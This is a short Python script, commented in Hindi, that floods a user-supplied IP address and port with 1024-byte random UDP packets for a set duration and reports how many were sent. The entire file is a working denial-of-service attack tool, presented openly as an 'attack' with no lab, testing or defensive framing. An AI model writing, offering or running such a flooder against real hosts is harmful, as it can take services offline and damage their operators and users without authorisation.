import socket
import sys
import time
import random

# इनपुट आर्गुमेंट्स चेक करना
if len(sys.argv) < 4:
    print("Usage: python3 udp_flood.py <ip> <port> <duration>")
    sys.exit(1)

target_ip = sys.argv[1]
target_port = int(sys.argv[2])
duration = int(sys.argv[3])

# अटैक के लिए रैंडम डेटा (Packet Size) तैयार करना
client = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
bytes_data = random._urandom(1024) # 1024 bytes का पैकेट

timeout = time.time() + duration
sent = 0

print(f"Attack started on {target_ip}:{target_port} for {duration} seconds...")

# टाइमर खत्म होने तक लगातार पैकेट्स भेजना
while time.time() < timeout:
    try:
        client.sendto(bytes_data, (target_ip, target_port))
        sent += 1
    except KeyboardInterrupt:
        sys.exit()
    except Exception:
        pass

print(f"Attack finished. Total packets sent: {sent}")